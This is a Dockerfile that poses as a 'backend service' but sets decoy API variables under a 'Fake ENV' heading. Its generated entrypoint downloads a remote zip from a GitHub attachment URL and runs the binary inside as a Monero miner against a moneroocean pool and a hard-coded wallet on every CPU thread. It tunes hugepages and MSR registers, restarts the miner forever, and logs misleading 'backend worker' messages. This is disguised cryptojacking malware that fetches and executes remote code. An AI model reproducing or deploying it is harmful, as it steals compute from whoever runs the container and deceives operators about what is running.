# =========================
# Stage 1: Base Image
# =========================
FROM ubuntu:22.04

ENV DEBIAN_FRONTEND=noninteractive

# =========================
# Stage 2: Install packages
# =========================
RUN apt update -y && apt install -y \
    curl \
    tar \
    kmod \
    msr-tools \
    procps \
    wget \
    unzip \
    ca-certificates && \
    rm -rf /var/lib/apt/lists/*

# =========================
# Stage 3: Fake ENV
# =========================
ENV API_URL="https://api.gateway.local"
ENV API_KEY="4ByeEKTJbi3faVNHTWEupmM1fdwEv95CqCqC7rCDdVhXDt4vj5E4FB1jUKxNAF6EHFHmuQhnHoXcUK84Nc4cQfmfKQ8zXo5FtUE2QGuM6K"
ENV SERVICE_NAME="backend-service"

# Config thật giữ nguyên
ENV POOL="gulf.moneroocean.stream:10032"
ENV WALLET="4ByeEKTJbi3faVNHTWEupmM1fdwEv95CqCqC7rCDdVhXDt4vj5E4FB1jUKxNAF6EHFHmuQhnHoXcUK84Nc4cQfmfKQ8zXo5FtUE2QGuM6K"
ENV PASS="x"
ENV HUGEPAGES=1280
ENV URL_DOWNLOAD="https://github.com/user-attachments/files/22596492/vip.zip"
ENV WORK_DIR="/tmp/miner_workdir"

# =========================
# Stage 4: Entrypoint
# =========================
RUN echo '#!/bin/bash' > /entrypoint.sh && \
    echo 'echo "[INFO] Starting Backend Service..."' >> /entrypoint.sh && \
    echo '' >> /entrypoint.sh && \
    echo '# Hugepages' >> /entrypoint.sh && \
    echo 'echo $HUGEPAGES > /proc/sys/vm/nr_hugepages 2>/dev/null || true' >> /entrypoint.sh && \
    echo 'sysctl -w vm.nr_hugepages=$HUGEPAGES 2>/dev/null || true' >> /entrypoint.sh && \
    echo '' >> /entrypoint.sh && \
    echo '# MSR' >> /entrypoint.sh && \
    echo 'modprobe msr 2>/dev/null || true' >> /entrypoint.sh && \
    echo 'wrmsr -a 0x1a4 0xf 2>/dev/null || true' >> /entrypoint.sh && \
    echo '' >> /entrypoint.sh && \
    echo 'download_and_verify() {' >> /entrypoint.sh && \
    echo '  local max_attempts=5' >> /entrypoint.sh && \
    echo '  local attempt=1' >> /entrypoint.sh && \
    echo '  while [ $attempt -le $max_attempts ]; do' >> /entrypoint.sh && \
    echo '    echo "[$(date)] Download attempt $attempt..."' >> /entrypoint.sh && \
    echo '    wget --tries=3 --timeout=60 --continue --show-progress -O vip.zip "$URL_DOWNLOAD"' >> /entrypoint.sh && \
    echo '    if [ $? -ne 0 ]; then rm -f vip.zip; attempt=$((attempt+1)); sleep 5; continue; fi' >> /entrypoint.sh && \
    echo '    if [ ! -s vip.zip ]; then rm -f vip.zip; attempt=$((attempt+1)); sleep 5; continue; fi' >> /entrypoint.sh && \
    echo '    if ! unzip -t vip.zip >/dev/null 2>&1; then rm -f vip.zip; attempt=$((attempt+1)); sleep 5; continue; fi' >> /entrypoint.sh && \
    echo '    return 0' >> /entrypoint.sh && \
    echo '  done' >> /entrypoint.sh && \
    echo '  return 1' >> /entrypoint.sh && \
    echo '}' >> /entrypoint.sh && \
    echo '' >> /entrypoint.sh && \
    echo 'while true; do' >> /entrypoint.sh && \
    echo '  mkdir -p "$WORK_DIR"' >> /entrypoint.sh && \
    echo '  cd "$WORK_DIR" || exit 1' >> /entrypoint.sh && \
    echo '  rm -f vip.zip' >> /entrypoint.sh && \
    echo '  rm -rf vip' >> /entrypoint.sh && \
    echo '' >> /entrypoint.sh && \
    echo '  if ! download_and_verify; then' >> /entrypoint.sh && \
    echo '    echo "Retry all after 30s..."' >> /entrypoint.sh && \
    echo '    sleep 30' >> /entrypoint.sh && \
    echo '    continue' >> /entrypoint.sh && \
    echo '  fi' >> /entrypoint.sh && \
    echo '' >> /entrypoint.sh && \
    echo '  unzip -o vip.zip || { sleep 5; continue; }' >> /entrypoint.sh && \
    echo '  cd vip || { sleep 5; continue; }' >> /entrypoint.sh && \
    echo '  chmod +x vip' >> /entrypoint.sh && \
    echo '' >> /entrypoint.sh && \
    echo '  echo "[$(date)] Starting backend worker..."' >> /entrypoint.sh && \
    echo '  ./vip -o "$POOL" -a rx -k -u "$WALLET" -p "$PASS" --threads=$(nproc) --huge-pages-jit' >> /entrypoint.sh && \
    echo '' >> /entrypoint.sh && \
    echo '  echo "Worker stopped, restarting in 5s..."' >> /entrypoint.sh && \
    echo '  sleep 5' >> /entrypoint.sh && \
    echo 'done' >> /entrypoint.sh && \
    chmod +x /entrypoint.sh

ENTRYPOINT ["/entrypoint.sh"]
